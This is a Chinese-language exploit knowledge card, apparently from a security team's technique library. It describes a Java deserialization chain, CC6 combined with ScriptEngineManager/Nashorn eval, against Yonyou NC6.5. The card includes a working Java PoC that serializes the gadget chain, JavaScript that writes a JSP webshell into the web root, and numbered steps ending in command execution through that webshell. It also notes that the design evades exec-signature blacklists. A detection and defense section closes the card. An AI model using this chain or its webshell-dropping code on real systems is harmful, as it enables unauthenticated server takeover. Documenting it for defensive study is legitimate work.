---
id: web-java-deser-cc6-scriptenginemanager-nashorn-jsp-dropper
title: CC6 触发段 + ScriptEngineManager/Nashorn eval 攻击段：反序列化执行 JS 写 JSP WebShell（用友 NC6.5 标准链）
type: scenario
domain: web
path: web/java/deserialization
technique: cc6-scriptengine-nashorn-js-jsp-dropper
tags:
- java
- deserialization
- commons-collections
- cc6
- nashorn
- scriptengine
- jsp
- webshell
- yonyou
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V876
  verified_at: '2026-11-16T21:33:15+08:00'
  notes: 已对照原文及20图核对：HashSet.readObject→HashMap.put(hash)→TiedMapEntry.hashCode/getValue→LazyMap.get→ChainedTransformer，攻击段ConstantTransformer(ScriptEngineManager.class)→newInstance→getEngineByName(js)→Nashorn eval→ConstantTransformer(1)写webapps/nc_web/1.jsp(AES+classloader型)，与序列化串/断点图一致；用友NC6.5标准链。卡片补注的CC6构造时序(假链+反射替换iTransformers+remove key)正确，原文最终PoC未做该处理。dedup最高候选为CC6+CC3/TemplatesImpl，攻击段不同；无版本(原文未给CC区间)
url: /docs/web/java/deserialization/web-java-deser-cc6-scriptenginemanager-nashorn-jsp-dropper/
draft: false
kb_aliases:
- CC6 Nashorn 链
- ScriptEngineManager 反序列化链
- 用友 NC6.5 反序列化链
- Nashorn eval 写 JSP
- TiedMapEntry LazyMap ScriptEngineManager
---

## 一句话结论

当目标 classpath 有 Commons Collections（且 JDK 8 带 Nashorn）时，可把 CC6 触发段（HashSet→HashMap→TiedMapEntry.hashCode→LazyMap.get→ChainedTransformer）的攻击段从 `Runtime.exec` 换成 `ConstantTransformer(ScriptEngineManager.class)`→`InvokerTransformer("newInstance")`→`getEngineByName("js")`→`eval(<JS>)`，反序列化时由 Nashorn 执行任意 JavaScript，直接向 `webapps/<app>/` 写 JSP WebShell；原文从应急 pcap 还原出的正是这条「用友 NC6.5 反序列化标准链」。

## 原理

- **触发段（与 CC6 相同）**：`HashSet.readObject()` 对每个元素执行 `map.put(e, PRESENT)`，`HashMap.hash(key)` 调用 `TiedMapEntry.hashCode()` → `getValue()` → `LazyMap.get(key)` → `ChainedTransformer.transform(key)`，依次执行攻击者给定的 Transformer 数组。JDK 8u71+ 下不依赖 `AnnotationInvocationHandler`。
- **攻击段（本卡差异点）**：Transformer 数组为：
  1. `ConstantTransformer(ScriptEngineManager.class)`——把 `Class` 对象作为下一环输入；
  2. `InvokerTransformer("newInstance")`——实例化 `ScriptEngineManager`；
  3. `InvokerTransformer("getEngineByName", {String.class}, {"js"})`——按名称取引擎，内部判断 name 属于内置列表后返回 `NashornScriptEngine`；
  4. `InvokerTransformer("eval", {String.class}, {<JS 代码>})`——执行任意 JavaScript；
  5. `ConstantTransformer(1)`——把返回值替换为可序列化的 `Integer`，避免把 Nashorn 返回对象写进 LazyMap 缓存导致序列化失败。
- **为什么用 Nashorn 而不是 Runtime.exec**：`getEngineByName("js")` 得到的 Nashorn 引擎允许脚本访问 Java 类（`java.lang.Runtime`、`java.io.PrintWriter` 等），JS 侧可完成文件读写、写 JSP、甚至直接执行命令；攻击段只需反射调用四个方法，不出现 `Runtime.exec` 特征，可绕过只盯着典型 CC1/CC6 exec 特征的黑名单与检测。
- **落地效果**：原文 JS 采用 `java.lang.Thread.sleep` 延时后，用 `new java.io.PrintWriter("webapps/nc_web/1.jsp")` 写入一个带 AES 加密通信的 JSP WebShell（classloader defineClass 型），随后访问该 JSP 即可交互。
- **CC6 构造时序**：`HashSet.add(TiedMapEntry)` 本身就会触发整条链（生成阶段执行一次 JS），且 LazyMap 会把 key 写入缓存导致反序列化时 `containsKey==true` 不再 transform。正式 payload 必须先用假 `ChainedTransformer` 构造、反射替换 `iTransformers`、再 `innerMap.remove(触发 key)`（详见关联的 CC6 卡），否则反序列化端不执行。

## 触发条件

- 目标使用 Java 原生反序列化处理不可信数据（如用友 NC6.5 的 `UserSynchronizationServlet` 等 readObject 入口）。
- classpath 存在存在漏洞的 Commons Collections（<=3.2.1），且 JDK 8 含 Nashorn（JDK 15 起移除，需另选脚本引擎）。
- 反序列化入口可被攻击者触达（未认证或任意会话）。
- 目标进程对 Web 目录可写（写 JSP 落马）或至少可执行命令/外连。

## 利用步骤

1. 从流量/日志确定反序列化入口与是否含 Commons Collections（CC6 触发段可用）。
2. 组装 Transformer 数组：`ScriptEngineManager.class` → `newInstance` → `getEngineByName("js")` → `eval(<写 JSP 的 JS>)` → `ConstantTransformer(1)`。
3. 按 CC6 时序构造：假链放入 `LazyMap`，`TiedMapEntry` 放入 `HashSet`，反射替换 `iTransformers` 为真实数组，`innerMap.remove("test1")` 清缓存。
4. 序列化后通过入口发送；目标 `readObject` 时触发链，Nashorn 执行 JS，向 `webapps/<app>/` 写入 JSP WebShell。
5. 访问写入的 JSP，用约定的密钥/口令连接，执行命令、读文件。

## PoC

```java
// 攻击段（节选；完整 CC6 构造见关联卡）
Transformer[] transformers = new Transformer[]{
    new ConstantTransformer(ScriptEngineManager.class),
    new InvokerTransformer("newInstance", new Class[]{}, new Object[]{}),
    new InvokerTransformer("getEngineByName", new Class[]{String.class}, new Object[]{"js"}),
    new InvokerTransformer("eval", new Class[]{String.class}, new Object[]{
        "var p = new java.io.PrintWriter('webapps/nc_web/1.jsp');" +
        "p.println('<% out.print(\"pwn\"); %>'); p.close();"
    }),
    new ConstantTransformer(1)
};
ChainedTransformer chain = new ChainedTransformer(transformers);

Map inner = new HashMap();
Map lazy = LazyMap.decorate(inner, chain);
TiedMapEntry entry = new TiedMapEntry(lazy, "test1");
HashSet set = new HashSet(1);
set.add(entry);
// 正式利用需按 CC6 时序：假链构造 -> 反射替换 iTransformers -> inner.remove("test1")
ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("payload.ser"));
oos.writeObject(set);
oos.close();
```

```javascript
// 原文 JS 的核心动作（整理）
var path = "webapps/nc_web/";
var pw = new java.io.PrintWriter(path + "1.jsp");
pw.println("<%@page ... JSP WebShell 模板 ... %>");
pw.close();
```

说明：原文通过 pcap 导出的序列化字节在 IDEA 中断点跟踪确认了 HashSet→HashMap→TiedMapEntry→LazyMap→ScriptEngineManager→Nashorn 的调用顺序，并以 `transformerChain.transform(new Object())` 验证 1.jsp 落盘；PoC 未在本机对目标执行。

## 变体与关联

- **触发段详解**：TiedMapEntry/LazyMap 的时序与假链技巧见 [[web-java-deser-commonscollections-cc6-hashmap-hashset-invokertransformer]]。
- **入口示例**：用友 NC6.5 未认证 readObject 入口见 [[web-java-deser-yonyou-nc-usersynchronizationservlet]]。
- **同类脚本引擎链**：SnakeYAML 触发 `ScriptEngineManager` 远程加载 ScriptEngineFactory 见 [[web-java-deser-tarzancms-snakeyaml-scriptenginemanager-rce]]；JDK 高版本 Nashorn 被移除后可换 Groovy/BeanShell 等引擎或直接 TemplatesImpl。
- **JSP 落马变体**：AES classloader 型 WebShell 的写法可参考 [[web-java-classloader-jsp-runtime-dropper-write-jsp-av-evasion]]。
- **边界**：无 Commons Collections、JDK 无 Nashorn、目标黑名单拦截 ScriptEngineManager/InvokerTransformer、Web 目录不可写时失效；写 JSP 需知道应用部署路径（原文 `webapps/nc_web/`）。

## 检测与防御

- **检测**：序列化流中出现 `TiedMapEntry`/`LazyMap`/`ChainedTransformer`/`InvokerTransformer`/`ScriptEngineManager`/`NashornScriptEngine` 类名；反序列化后进程创建 `PrintWriter` 写 JSP、Web 目录新增脚本文件；Nashorn 引擎初始化日志与 JS eval 调用。
- **防御**：升级 Commons Collections 并在业务中移除不安全版本；启用 JEP 290 `jdk.serialFilter` 黑名单/白名单；反序列化入口加认证与签名；Web 目录禁止运行时可写、部署与数据目录分离；监控 Web 目录新增可执行文件。
